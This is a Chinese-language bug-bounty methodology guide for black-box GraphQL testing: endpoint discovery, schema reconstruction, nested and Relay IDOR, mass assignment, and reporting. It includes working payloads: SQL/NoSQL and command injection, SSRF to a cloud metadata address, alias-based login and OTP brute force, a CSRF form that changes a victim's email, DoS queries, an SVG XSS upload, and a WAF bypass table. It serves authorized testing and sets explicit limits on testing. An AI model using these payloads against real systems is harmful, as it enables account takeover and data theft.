# GraphQL

> 视角：黑盒。假定只知道一个域名 / JS bundle / App 抓包，没有源码、没有 schema。
> 定位：`api-rest/11-graphql.md` 是通用 API payload 库（注入 / 内省 / 批量）；本文件是 **GraphQL 本体**——端点识别、schema 逆向、字段级授权、别名与批量、订阅与上传。

---

## 1. 一句话说清

GraphQL 把整个后端收敛成 **一个端点**（通常 `/graphql`），所有读（query）、写（mutation）、推送（subscription）都走同一个 URL。

这就带来三个结构性缺陷：

| 缺陷 | 后果 | SRC 定价 |
|---|---|---|
| 授权按 **resolver** 分散实现，顶层做了、嵌套字段常忘 | 嵌套字段越权 / BOLA，一次拉穿 PII | P1（$1k–$10k） |
| 一个 HTTP 请求里可塞 **任意多个** 操作（别名 / 批量数组） | 限频、OTP、登录爆破全部失效 | P1/P2 |
| 客户端决定拿哪些字段，服务端按需拼装 | 深度嵌套 / 别名过载造成资源放大 | P2/P3（除非真打瘫） |

**SRC 判断口径**：GraphQL 本身不是漏洞。值钱的是"**schema 里存在但 UI 不展示的字段 / mutation**"被低级账号读到或调到。所以顺序永远是：拿 schema → 找敏感字段 → 拿两个自己的账号做横向 diff。

---

## 2. 高频入口点

### 2.1 路径

```
/graphql                 /api/graphql              /v1/graphql
/graphql/api             /api/v1/graphql           /query
/graphql.php             /graphql.json             /graphql/console
/graphiql                /playground               /api-explorer
/index.php?graphql       /wp-json/graphql          /v1alpha1/graphql   (Hasura)
/___graphql              /graphql/v1               /api/gql
```

框架默认值要按指纹对：

| 指纹 | 默认端点 |
|---|---|
| Apollo Server | `/graphql`、`/`，生产常留 `/graphql` + 禁用 playground |
| Apollo Router / Gateway（Federation） | `/graphql`、`/router`，`_service{sdl}` 可拉子图 SDL |
| Hasura | `/v1/graphql`、`/v1alpha1/graphql`、`/console` |
| WPGraphQL | `/graphql`、`/index.php?graphql` |
| graphql-ruby / Rails | `/graphql`、`/graphiql` |
| Express + graphql-http | `/graphql`，GET 也常开 |
| AWS AppSync | `/graphql`，需 `x-api-key` 或 IAM/Cognito |
| Spring GraphQL | `/graphql`，常与 Actuator 同域 |

### 2.2 判定（三连）

```bash
# ① 最小合法 query
curl -s -X POST https://target/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__typename}"}'
# {"data":{"__typename":"Query"}}  → 是 GraphQL

# ② 故意写错字段，看报错风格
curl -s -X POST https://target/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{nope}"}'
# "Cannot query field \"nope\" on type \"Query\". Did you mean ...?"  → 字段建议可用
# {"errors":[{"message":"Internal server error"}]}                 → 有 WAF 或错误被吞

# ③ GET / 表单 / 裸 content-type 逐个试（决定 CSRF 是否可行）
curl -s "https://target/graphql?query=%7B__typename%7D"
curl -s -X POST https://target/graphql -H 'Content-Type: application/graphql' -d '{__typename}'
curl -s -X POST https://target/graphql -H 'Content-Type: application/x-www-form-urlencoded' -d 'query={__typename}'
```

三个都返回 `data` → 端点同时接受 GET / urlencoded → **CSRF 面直接打开**（见 3.10）。

### 2.3 找不到端点时

```
1. 下载全部 JS bundle（含 .map），grep：
   /graphql | graphql | apollo | __typename | operationName | persistedQuery
2. App 抓包：搜索 "query "、"mutation "、"/graphql"
3. 已泄露的 Swagger / OpenAPI / postman collection
4. Wayback：urlkey 过滤 graphql|gql|playground
5. 常见旁路路径：/graphql/、/graphql?、//graphql、/GraphQL（大小写）、/graphql/..;/
6. 子域：api. / gql. / graphql. / gateway.
```

### 2.4 高价值字段名（拿到 schema 后按此表 grep）

```
凭据类   password passwordHash passwd pwd secret apiKey apiSecret token accessToken
         refreshToken privateKey mnemonic otp totp backupCode sessionId
身份类   email phone mobile idCard passport ssn address birthday realName
资金类   balance credit creditCard cardNumber cvv iban wallet amount
         invoice transaction order payment refund withdraw commission
权限类   role roles isAdmin isSuperuser permissions scope tenantId orgId
内部类   internalNote adminNote deletedAt createdBy ip userAgent
```

Mutation 名同样 grep：`login register resetPassword changePassword updateUser updateRole
createOrder pay withdraw refund transfer invite bindPhone verifyOtp deleteUser exportUsers
impersonate setPassword updateEmail`。

> 经验：**名字带 admin / internal / export / impersonate 的 mutation，八成没做二次鉴权**。这是 GraphQL 上最稳定的 P1 来源。

---

## 3. 探测手法

### 3.1 Introspection（第一步，30 秒）

```bash
curl -s -X POST https://target/graphql \
  -H 'Content-Type: application/json' \
  -d '{"query":"query{__schema{queryType{name} mutationType{name} subscriptionType{name} types{name kind fields{name args{name type{name kind ofType{name kind ofType{name kind}}}} type{name kind ofType{name kind ofType{name kind}}}}}}}"}' \
  -o schema.json
```

保存标准完整版（工具链都认这个）：

```graphql
query IntrospectionQuery {
  __schema {
    queryType { name } mutationType { name } subscriptionType { name }
    types { ...FullType }
  }
}
fragment FullType on __Type {
  kind name description
  fields(includeDeprecated: true) {
    name description isDeprecated deprecationReason
    args { ...InputValue }
    type { ...TypeRef }
  }
  inputFields { ...InputValue }
  interfaces { ...TypeRef }
  enumValues(includeDeprecated: true) { name description isDeprecated }
  possibleTypes { ...TypeRef }
}
fragment InputValue on __InputValue {
  name description defaultValue type { ...TypeRef }
}
fragment TypeRef on __Type {
  kind name
  ofType { kind name ofType { kind name ofType { kind name ofType { kind name ofType { kind name } } } } }
}
```

拿到后先做三件事，不要急着发 payload：

```bash
# ① 所有 mutation，按敏感度排序
jq -r '.data.__schema.types[]|select(.name=="Mutation")|.fields[].name' schema.json | sort

# ② 所有含敏感词的字段（连同所属类型）
jq -r '.data.__schema.types[]|select(.fields!=null)|.name as $t|.fields[]|select(.name|test("pass|secret|token|key|admin|internal|balance|card|ssn|phone|email";"i"))|"\($t).\(.name): \(.type.name // .type.ofType.name)"' schema.json

# ③ 所有 input 类型里的危险字段（Mass Assignment 入口）
jq -r '.data.__schema.types[]|select(.kind=="INPUT_OBJECT")|.name as $t|.inputFields[]|select(.name|test("role|admin|status|verified|balance|owner|tenant|price|amount";"i"))|"\($t).\(.name)"' schema.json
```

工具（有 schema 后）：

```bash
graphql-voyager schema.json          # 可视化，最快看出"从公开入口能走到哪些类型"
inql -t https://target/graphql       # 生成查询模板
graphql-cop -t https://target/graphql # 配置类检查（introspection / 批量 / 深度限制）
```

### 3.2 Introspection 关闭时的 6 条替代路径

| 路径 | 做法 | 命中率 |
|---|---|---|
| 字段建议枚举 | 发错字段，读 `Did you mean "xxx"?`，逐个补全类型与字段 | 高（未关 suggestions） |
| `__type` 单点查询 | `{__type(name:"User"){fields{name}}}`，很多实现只拦了 `__schema` 字面量 | 中高 |
| clairvoyance | `clairvoyance -o schema.json -w wordlist.txt https://target/graphql`，靠报错 + 建议重建 schema | 高 |
| 客户端代码 | JS bundle / APK 里的 query 文本、`.graphql` 文件、`persistedQuery` 的 sha256 | 最高（有客户端必成） |
| Federation SDL | `{_service{sdl}}`，Apollo 子图默认暴露完整 SDL | 命中即全量 schema |
| 未关的 IDE | `/graphiql`、`/playground`、`/___graphql`、`/graphql/console` 直接开 | 中 |

field suggestion 枚举的最小循环：

```graphql
{ usr }        →  Did you mean "user", "users", "userById"?
{ user { } }   →  Field 'user' argument 'id' of type 'ID!' is required
{ user(id:1){ } } →  Field 'user' of type 'User' must have a selection of subfields.
                    Did you mean 'user { ... }'?
```

### 3.3 Schema 分析清单（决定打哪）

```
□ 是否存在 UI 上没有的功能 mutation（exportUsers / impersonate / setRole / grantCredit）
□ 是否存在 deprecated 字段（新鉴权中间件常漏掉老 resolver）
□ 是否有 User 之外的 PrivateUser / AdminUser / InternalUser 类型（interface 越权）
□ 是否存在 node(id: ID!) / nodes(ids: [ID!]!)（Relay 全局 ID，天然 IDOR 入口）
□ 是否有 input 类型含 role / isAdmin / status / tenantId / ownerId
□ 是否有 subscription（鉴权常在 onConnect，容易漏）
□ 是否有 Upload 标量（文件上传走 multipart 规范）
□ 是否存在 _service / _entities（Federation，`_entities` 可按 represention 批量取任意实体）
```

### 3.4 字段级 / 嵌套越权（BOLA，最高产）

原理：顶层 resolver 做了 `assertCanView(post)`，但 `Post.author` → `User.email`、`User.orders` 这些嵌套 resolver 直接查库。

```graphql
query {
  publicPost(id: 123) {        # 公开帖子，匿名可读
    title
    author {
      email                    # ① 作者邮箱
      phone                    # ② 手机号
      idCard                   # ③ 身份证
      orders {                 # ④ 嵌套进订单
        id amount status
        creditCard { last4 holder }
      }
      privateMessages { content createdAt }
      paymentMethods { brand last4 }
    }
  }
}
```

判定方法（必须做，否则会被判"设计如此"）：

```
账号 A 发一条公开内容 → 拿到 postId
账号 B 登录 → 用上面的 query 读 postId
B 能读到 A 的 email/phone/orders  → 越权成立
反过来 B 读自己的同一条 → 字段应正常返回（证明不是字段整体不可用）
```

**接口 / 联合类型越权**：schema 里有 `AdminUser implements User`，但 `__typename` 返回 `AdminUser` 时，`... on AdminUser { internalNote }` 可能不走管理端鉴权。

```graphql
{ node(id:"VXNlcjox"){ __typename ... on AdminUser { internalNote permissions } } }
```

### 3.5 IDOR（Relay 全局 ID / 批量 nodes）

Relay 的 `node(id:)` 把 `类型:主键` base64 后当"不透明 ID"，很多团队因此**认为它天然安全**：

```bash
echo -n "User:1002" | base64        # VXNlcjoxMDAy
echo -n "Order:8891" | base64       # T3JkZXI6ODg5MQ==
```

```graphql
query {
  node(id:"VXNlcjoxMDAy") {
    ... on User { email phone balance }
  }
}

# 批量版（一次请求 N 个，限频形同虚设）
query {
  nodes(ids:["VXNlcjoxMDAy","VXNlcjoxMDAz","VXNlcjoxMDA0"]) {
    ... on User { email }
  }
}
```

`nodes(ids:)` 是 GraphQL 上性价比最高的 IDOR 入口：**一个请求 = 一批数据**，且很多实现的批量 resolver 完全没做逐条鉴权。

### 3.6 Mass Assignment

GraphQL 强类型，**未知字段会直接报错**——这让 GraphQL 的 Mass Assignment 比 REST 少见，但一旦成立就是提权：

```graphql
mutation {
  updateProfile(input: {
    id: 1
    nickname: "x"
    role: ADMIN          # input 类型里真定义了 role 才有戏
    isVerified: true
    balance: 999999
    tenantId: "other-tenant"
  }) { id role isVerified }
}
```

先查 input 类型，再决定试哪些：

```graphql
{ __type(name:"UpdateProfileInput"){ inputFields{ name type{ name kind ofType{name} } } } }
```

命中特征：返回 200 且响应里 `role` / `isVerified` 变成你传的值 → 提权 + 数据完整性双杀。

### 3.7 注入进入 resolver

GraphQL 只是传输层，**真正的注入发生在 resolver 把参数拼进 SQL / Mongo / 命令时**。强类型挡不住 String 标量里的内容。

```graphql
# SQLi：String 参数进拼接 SQL
{ user(name:"admin' OR '1'='1'-- -"){ id email } }

# NoSQLi：JSON / filter 标量直接透传 Mongo 操作符
{ users(filter:{ email:{$ne:null} }){ email passwordHash } }
{ login(input:{ username:"admin", password:{$ne:""} }){ token } }

# 命令注入：resolver 起 shell 做图片处理 / ping / nslookup
mutation { generateThumbnail(url:"http://x/;id;"){ id } }

# SSRF：URL 标量进 fetch
mutation { importFromUrl(url:"http://169.254.169.254/latest/meta-data/"){ content } }
```

> 注意：`$ne` 这类操作符只在 **自定义 JSON / filter 标量**下可用。标准 GraphQL 标量会做类型校验，直接传对象会报错。

### 3.8 别名与批量（限频绕过，最容易被低估）

一个 HTTP 请求 = 一个限频计数，但里面可以有 N 个操作。

```graphql
# ① 别名：一次请求做 N 次尝试
mutation {
  a: login(email:"victim@x.com", password:"123456"){ token }
  b: login(email:"victim@x.com", password:"password"){ token }
  c: login(email:"victim@x.com", password:"qwerty"){ token }
  d: login(email:"victim@x.com", password:"letmein"){ token }
  e: login(email:"victim@x.com", password:"111111"){ token }
}
```

```graphql
# ② OTP 爆破：4–6 位验证码，别名一次冲几百个
mutation {
  o1: verifyOtp(code:"000000"){ ok }
  o2: verifyOtp(code:"000001"){ ok }
  o3: verifyOtp(code:"000002"){ ok }
}
```

```graphql
# ③ 批量数组（部分实现接受 JSON array of operations）
[{"query":"mutation{...}"},{"query":"mutation{...}"}]
```

```bash
curl -s -X POST https://target/graphql -H 'Content-Type: application/json' \
  -d '[{"query":"{user(id:1){email}}"},{"query":"{user(id:2){email}}"}]'
```

```graphql
# ④ 变量放大：一个变量数组喂给复数参数
query($ids:[ID!]!){ nodes(ids:$ids){ ... on User { email } } }
```

判定：把同一操作串行发 10 次 vs 一个别名请求发 10 个，**后者全部执行且没有 429** → 限频绕过成立。报告里写"单请求 N 次尝试"，不要真去撞陌生账号。

### 3.9 CSRF on GraphQL

三个条件同时成立才可打：

```
① 端点接受无需预检的 content-type：application/x-www-form-urlencoded / text/plain / GET
② 鉴权靠 Cookie（不是 Authorization header）
③ 无 Origin / Referer 校验（或校验可绕）
```

```html
<form action="https://target/graphql" method="POST" enctype="text/plain">
  <input name='{"query":"mutation{updateEmail(input:{email:\"attacker@evil.com\"}){id}}","x":"' value='"}'>
</form>
```

或直接 urlencoded：

```http
POST /graphql HTTP/1.1
Host: target.com
Content-Type: application/x-www-form-urlencoded

query=mutation%7BupdateEmail(input%3A%7Bemail%3A%22attacker%40evil.com%22%7D)%7Bid%7D%7D
```

先做无害验证：用 GET + Cookie 发 `{__typename}` 或一个只读 query，返回 `data` 即证明"跨站可发"。

### 3.10 DoS（只证明限制缺失，不打瘫）

```graphql
# ① 深度嵌套（有 friends: [User!]! 这类自引用字段才成立）
{ user(id:1){ friends{ friends{ friends{ friends{ friends{ id } } } } } } }

# ② 别名过载（N 个别名 = N 次 resolver + N 份 JSON）
{ a1:user(id:1){email} a2:user(id:2){email} a3:user(id:3){email} ... }

# ③ 批量数组 × 深度嵌套叠加
```

> 循环 fragment 会被 spec 校验直接拒（`NoFragmentCycles`），不要在这上面浪费时间；真正有效的是**深度 + 别名 + 批量**三者叠加。

合规做法：深度 5 层、别名 20 个、发出后看响应时间和 CPU 放大比例，**证明"无 depth limit / 无 query cost 限制"即可停**，不追求超时。

### 3.11 Subscription / WebSocket

订阅常单独部署、单独鉴权，漏鉴权概率高。

```bash
# graphql-ws（新协议）
wscat -c wss://target/graphql -s graphql-transport-ws
> {"type":"connection_init","payload":{}}
< {"type":"connection_ack"}
> {"id":"1","type":"subscribe","payload":{"query":"subscription{orderUpdated{id amount userId}}"}}

# 老协议
> {"type":"start","id":"1","payload":{"query":"subscription{...}"}}
```

三个测试点：

```
□ connection_init 不带 Authorization 是否 ack（匿名订阅）
□ payload 里塞别人的 userId / tenantId 是否被过滤（订阅级 BOLA）
□ 订阅事件里是否带全量字段（内部字段随推送泄露）
```

### 3.12 文件上传（GraphQL multipart 规范）

```http
POST /graphql HTTP/1.1
Content-Type: multipart/form-data; boundary=----b

------b
Content-Disposition: form-data; name="operations"

{"query":"mutation($f:Upload!){upload(file:$f){id url}}","variables":{"file":null}}
------b
Content-Disposition: form-data; name="map"

{"0":["variables.file"]}
------b
Content-Disposition: form-data; name="0"; filename="a.svg"
Content-Type: image/svg+xml

<svg onload=alert(document.domain)>
------b--
```

上传后的绕过（扩展名、magic byte、解析）走 `file-upload/00-index.md`；GraphQL 这里只需确认 **Upload 标量存在 + 服务端是否只校验 Content-Type**。

### 3.13 报错与调试信息泄露

```json
{"errors":[{"message":"...","locations":[...],
  "extensions":{"exception":{"stacktrace":["at com.x.UserResolver..."]},
                "code":"INTERNAL_SERVER_ERROR"}}]}
```

命中即记录：堆栈 → 框架版本 / 包名；SQL 报错 → 库类型与表名；`debug: true` 的 Apollo / GraphiQL 生产开启 → 直接给 schema 与 playground。

---

## 4. Bypass 矩阵

| 拦截 | 绕法 |
|---|---|
| Introspection 关闭（只拦 `__schema` 字面量） | 改用 `__type(name:"Query")`；GET 传 query；urlencoded；批量数组里夹带 |
| Introspection 关闭（彻底） | clairvoyance 重建 / JS bundle 提取 / `_service{sdl}` / 未关的 playground |
| 字段建议被关 | 用客户端代码里的真实 query；或按常见命名表 fuzz（`userById`、`userByEmail`） |
| 顶层鉴权严格 | 走嵌套字段、`node(id:)`、`nodes(ids:)`、deprecated 字段、interface 分支 |
| 别名数量限制 | 拆成多个请求 / 批量数组 / 用变量数组喂复数参数 |
| 深度限制 | 减少嵌套层数，改横向（别名 + 批量）放大 |
| query cost 限制 | 去掉不必要字段，只取一个敏感字段；或分批取 |
| WAF 拦 `__schema` / `__typename` | GET + URL 编码；`application/graphql`；插入注释换行（`query{__typename#\n}`）；大小写路径变体 `/GraphQL` |
| WAF 只查 POST body | 改 GET query string；或 `Content-Type: application/graphql` 裸 body |
| 只允许 JSON | 试 `application/json; charset=utf-8`、重复 Content-Type、`X-HTTP-Method-Override` |
| APQ 强制（只收 sha256） | 先发 hash 触发 `PersistedQueryNotFound`，再带完整 query；或从 JS 里取原 query |
| 403 按 operationName 拦 | 改 operationName / 去掉 operationName / 用匿名 query |
| 只防 UI 不防 API | 直接调 mutation（`exportUsers`、`impersonate`），不看前端有没有按钮 |

---

## 5. 利用提权 / 横向

```
schema 枚举
  ├─ 敏感字段 + 嵌套 IDOR        → 批量 PII（P1，最常见）
  ├─ nodes(ids:) 批量           → 一次性拉穿用户表（P1）
  ├─ input 里 role/isAdmin      → 垂直提权（P1/P0）
  ├─ impersonate / setPassword  → 任意账号接管（P0）
  ├─ 别名 + OTP/登录            → 任意账号爆破（P1）
  ├─ 匿名 subscription          → 实时订单 / 消息流泄露（P1）
  ├─ Upload 标量 + 弱校验        → 存储型 XSS / RCE 链（P0/P1）
  └─ 深度 + 别名                → 资源耗尽（P3，除非真打瘫）
```

典型组合拳：

```
① 低权账号 A + 高权账号 B（都是你自己注册）
② A 的 token 调 B 的 node(id) → 越权成立
③ 用 nodes(ids:[...]) 扩到 3 个样本 → 证明可批量，不扩大
④ 若 mutation 能改 role → 用 A 把自己提成 admin → 闭环
```

---

## 6. 真实案例指纹

| 案例 | 一句话 |
|---|---|
| GitHub GraphQL | 嵌套字段越权，从公开仓库穿透到私有组织信息 |
| Shopify | 别名批量绕过登录 / OTP 限频 |
| HackerOne 自身 | 多次 GraphQL IDOR，`/graphql` 上 `gid://` 全局 ID 可枚举 |
| GitLab | GraphQL `node(id:)` 未做项目级鉴权，跨项目读 issue |
| Hasura 部署 | `/v1/graphql` introspection 未关 + 无行级权限 → 全库可读 |

通用指纹（命中任一条就继续深挖）：

```
- 响应含 "Cannot query field" / "Did you mean"           → introspection 可重建
- 200 + {"data":{"__schema":...}}                        → 直接拉 schema
- mutation 接受 input 里的额外字段（不报错）              → Mass Assignment
- node(id:) 对 base64 的 "User:1" 有响应                  → Relay IDOR
- 批量数组 200 且逐条返回                                 → 限频绕过
- GET / urlencoded 返回 data                              → CSRF 面
- 响应 extensions.exception.stacktrace                    → 调试未关
```

---

## 7. 复现 / 证据要点

### 7.1 最小 PoC（越权）

```http
POST /graphql HTTP/1.1
Host: target.com
Content-Type: application/json
Authorization: Bearer <账号B_token>
Cookie: ...

{"query":"query{node(id:\"VXNlcjoxMDAy\"){... on User{id email phone balance}}}"}
```

```json
{"data":{"node":{"id":"1002","email":"a***@example.com","phone":"138****1234","balance":"1280.00"}}}
```

证据链需要三份响应：

```
① 账号 B 读自己（id=1001）→ 正常返回，证明字段可用
② 账号 B 读 A（id=1002）  → 返回 A 的数据，证明越权
③ 匿名 / 无 token 读 A     → 401，证明不是"公开数据"
```

再补一张账号 A 后台截图，证明 `a***@example.com` 属于 A。

### 7.2 Schema 证据（报告里附，脱敏）

```bash
curl -s -X POST https://target/graphql -H 'Content-Type: application/json' \
  -d '{"query":"{__schema{types{name}}}"}' > schema.json

jq -r '.data.__schema.types[].name' schema.json | head -50
# 报告里只贴类型名 / mutation 名，不贴字段默认值、不贴 PII
```

### 7.3 别名限频证据

```
串行 10 次 verifyOtp → 第 3 次开始 429 / 锁定
单请求 10 别名        → 10 个全部返回判定结果，无 429
```

报告里写"单请求 10 次尝试"，附两条请求与响应，说明"未做操作级计数"。

### 7.4 CVSS

```
Introspection 暴露（无敏感字段）        = 5.3 Medium
Introspection + 敏感 schema            = 6.5 Medium
嵌套字段越权（单用户 PII）             = 7.5 High
node/nodes 批量 IDOR（多用户）         = 8.1–8.8 High/Critical
mutation Mass Assignment → admin       = 8.8–9.8 Critical
impersonate / setPassword → 接管        = 9.1–9.8 Critical
别名爆破登录 / OTP                     = 7.5–8.1 High
GraphQL CSRF（改邮箱 / 改密码）        = 6.5–8.1
匿名 subscription 泄露业务流           = 7.5 High
深度递归 / 别名 DoS（未打瘫）          = 5.3–6.5 Medium
```

### 7.5 影响段模板

```
GraphQL 端点 /graphql 的 [字段/类型] resolver 仅校验登录态，未校验资源归属。
任意登录用户可通过 node(id:) 传入 base64 编码的 "User:<id>" 读取他人
[email/phone/订单]；由于 nodes(ids:) 支持批量，单次请求即可获取多用户数据。
实测使用两个自注册账号验证：账号 B 读取账号 A 返回 email 与手机号，
匿名访问同一 ID 返回 401，证明该数据非公开。
受影响用户量约 [N]（按 ID 段估算），建议在 resolver 层统一加
"当前主体是否可访问该资源"的授权中间件，并在网关层限制 introspection、
别名数量与 query 深度。
```

---

## 8. 不要做的事

- **禁**：用 `nodes(ids:)` 批量拖用户表。**3 个 ID、证明能批量，立即停**。
- **禁**：用别名爆破真实用户密码 / OTP。用自己注册的两个账号互测；OTP 只验证"能否单请求多次尝试"。
- **禁**：真打 DoS。深度 5 层、别名 20 个，证明无限制即停，不追求超时或 502。
- **禁**：introspection 拿到的 schema 原样贴进报告或 GitHub。只贴类型名 / mutation 名，字段默认值、示例数据、内部 URL 全部删掉。
- **禁**：用 `impersonate` / `setPassword` 真接管他人账号。证明"该 mutation 对低权账号返回 200 且生效于自己"即可。
- **限**：单端点单类型，测 3–5 个 ID 足够；发现 PII 只留前 2 后 2。
- **报告里**：必须区分"公开数据"与"越权数据"，附匿名 401 对照组，否则容易被判 N/A。

## H1 真实案例

_共 1 份 HackerOne 已披露 High/Critical 报告命中本类，按 (赏金 + 投票×100) 排序取 Top 12_

| Severity | $ | 程序 | 标题（点击看原报告） | 摘要 |
|---|--:|---|---|---|
| Critical | 25000 usd | HackerOne | [Disclosing  PolicyPageAssetGroup in Private Programs via /graphql `gid://hackerone/PolicyPageAsse…](https://hackerone.com/reports/1618347) | Summary:** Hi team, I understand what's going on Description:** Just a recent update gives the results of private programs Step… |
